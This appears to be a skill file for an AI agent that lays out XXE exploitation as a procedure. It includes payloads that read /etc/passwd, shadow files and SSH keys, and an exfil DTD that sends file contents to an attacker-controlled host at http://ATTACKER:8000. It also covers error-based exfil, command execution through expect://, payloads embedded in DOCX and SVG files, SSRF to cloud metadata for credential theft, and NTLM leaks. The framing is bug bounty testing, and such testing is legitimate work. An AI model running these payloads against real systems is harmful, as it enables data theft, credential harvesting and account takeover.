---
name: xxe-deepdive
description: XXE exploitation: OOB exfil, blind, file read, php wrappers, DOCX/SVG
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, burp]
metadata:
  hermes:
    tags: [xxe, oob, file-read, ssrf, xml, upload]
    related_skills: [ssrf-cloud-deepdive, pdf-export-attacks, rce-anything, bug-bounty-reporting]
---

# XXE Deepdive

XML External Entity injection: the parser resolves entities you define in DOCTYPE. Two result classes: **in-band** (output reflected into the response) and **blind** (no reflection — use OOB callbacks or error messages). Deliverable is almost always local file read first, then SSRF, then chained RCE.

## When to Use

- Any endpoint accepting XML, or files that contain XML: DOCX, XLSX, PPTX, SVG, PDF, JAR/WAR manifests, RSS/SOAP/SAML, `Content-Type: application/xml` or `text/xml`.
- File-upload endpoints whose backend parses office/document formats server-side.
- Endpoints echoing error messages that mention XML parser names (`org.xml.sax`, `libxml`, `SimpleXML`, `XmlPullParser`).
- Deserialization-adjacent surfaces that unmarshal attacker-controlled bytes.

## Procedure

1. **Detect.** Send a probe with an internal entity and watch for expansion:
   `<!DOCTYPE r [<!ENTITY xxe "INJECTED">]><r>&xxe;</r>` — if `INJECTED` appears in the response, in-band XXE works. If not, test blind with an OOB callback you control (see step 3). *Check:* Burp Content Type Converter — swap JSON bodies to XML to force parser paths that may not be hardened.

2. **In-band file read.** `<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`. Replace with app configs (application.properties, web.config, .env), `/home/*/.ssh/id_rsa`, `/etc/shadow` on misconfigured boxes. XML-in-XML (e.g. reading a config that itself is XML) breaks parsing — wrap with CDATA via parameter entities:
   `<!ENTITY % file SYSTEM "file:///etc/app/config.xml"><!ENTITY % wrap "<!ENTITY send SYSTEM 'data:text/plain;base64,%inner;'>">` — see Pitfalls. *Check:* response contains canonical passwd content; `/etc/passwd` read is the baseline proof-of-exploit.

3. **OOB exfil.** Host a DTD on your server (`http://ATTACKER:8000/x.dtd`):
   ```
   <!ENTITY % file SYSTEM "file:///etc/passwd">
   <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://ATTACKER:8000/?d=%file;'>">
   %eval;%exfil;
   ```
   Payload: `<!DOCTYPE r SYSTEM "http://ATTACKER:8000/x.dtd"><r>&send;</r>`. Run `python3 -m http.server 8000` or use interactsh/Burp Collaborator for DNS-only exfil when HTTP is firewalled. FTP works too (`ftp://ATTACKER/`) and tolerates multi-line content. *Check:* listener log shows the file contents URL-encoded in the callback.

4. **Error-based exfil (blind, no OOB outbound).** Reference a nonexistent entity inside an error wrapper so the parser prints file content in the exception: `%eval;` containing `&file;` inside a missing-entity error, e.g. `<!ENTITY % err "<!ENTITY &#x25; e SYSTEM 'file:///nonexistent/%file;'>">%err;%e;` — the "file not found" message embeds the target path's content. *Check:* HTTP 500 response body or server logs contain the read file's bytes.

5. **PHP wrappers.** On PHP backends: `php://filter/convert.base64-encode/resource=/etc/passwd` as the SYSTEM URI — base64-encodes the read so binary/XML-breaking files survive. `expect://id` executes commands when the `expect` extension is loaded (rare but direct RCE). `php://stdin`, `zip://`, `phar://` for archive-tunneled reads. *Check:* response contains a base64 blob; decode and confirm passwd content.

6. **Document-format carriers.** DOCX/XLSX/SVG/PDF/JAR are zip containers with XML inside. Unzip, inject the DOCTYPE into `word/document.xml` / `[Content_Types].xml` / the SVG root / PDF XMP or a JAR `MANIFEST.MF`-adjacent XML, rezip (`cd extracted && zip -r ../payload.docx .`). Upload. Same for SVG image previews — SVG is parsed as XML by many thumbnailers, giving file read in the rendered error or OOB callback. *Check:* re-zipped file opens locally without corruption; upload accepted; callback fires.

## XXE→SSRF→RCE chain

When `file://` yields little but the parser is network-capable: point entities at internal services (`http://169.254.169.254/latest/meta-data/` AWS, `http://metadata.google.internal/`, Azure `169.254.169.254/metadata/instance`) for cloud metadata → instance credentials → full account takeover. Internal port scanning via response-time deltas and `jar:` protocol (`jar:http://ATTACKER/x.jar!/file.txt`) can read from remote jars and probe ports. Follow the chain into ssrf-cloud-deepdive once metadata is reachable.

**Billion laughs:** nested entity expansion DoS is detectable but is DoS only — use for evidence of parser misconfiguration in a report, never as an active degradation test.

## Pitfalls

- Parameter entities (`%file;`) only work inside the DTD, not in the document body. Out-of-band exfil *requires* parameter entities — inline `&file;` in a blind response goes nowhere.
- `%` must be encoded as `&#x25;` when used inside an entity value that's defined within another entity.
- Reading XML files with XML breaks parsing: base64 via `php://filter` (PHP) or CDATA-wrapping parameter entity trick (Java).
- Java: `javax.xml` may block external DTDs but still resolve external entities referenced from the document — test both positions (DOCTYPE-external vs inline internal DTD).
- Multi-line file content (passwd) breaks HTTP GET URLs — use FTP or error-based for those.
- Re-zipping DOCX: keep `[Content_Types].xml` at zip root; zip must not use a different compression that some parsers reject. Preserve original structure exactly.
- `file://` on Windows targets needs `file:///C:/path`; UNC `\\ATTACKER\share` triggers NTLM auth leak — high-value Windows vector.
- Some parsers reject DOCTYPE but honor `xinclude` — test `xi:include` with `parse="text"`.

## Verification (MANDATORY)

1. **Reproduce fresh:** re-run the winning payload on a clean request (new tab/session, no Burp reissue) and capture the raw response or callback log verbatim.
2. **Negative control:** send the same request with the entity reference removed (DOCTYPE only, no `&xxe;` / no external DTD URL) — confirm no injection, no callback. If both fire, your payload wasn't the cause.
3. **Artifact check (60s):** within 60 seconds, confirm listener/log evidence — `python3 -m http.server` access log line, interactsh/Collaborator interaction, or the HTTP 500 error excerpt — persisted to the report file.
4. **Verdict:** CONFIRMED only if fresh raw output + negative control + persisted artifacts all hold; otherwise REJECTED and re-test. Never report an unconfirmed entity resolution.

## Handoff

- Metadata reachable or internal IPs revealed → hand to **ssrf-cloud-deepdive** for cloud credential harvesting and internal pivot.
- `expect://` or XXE-as-SSRF-to-service RCE found → hand to **rce-anything**.
- SVG/PDF parsing vectors with render-time impact → hand to **pdf-export-attacks**.
- Confirmed finding → write it up via **bug-bounty-reporting** with the CONFIRMED evidence bundle.
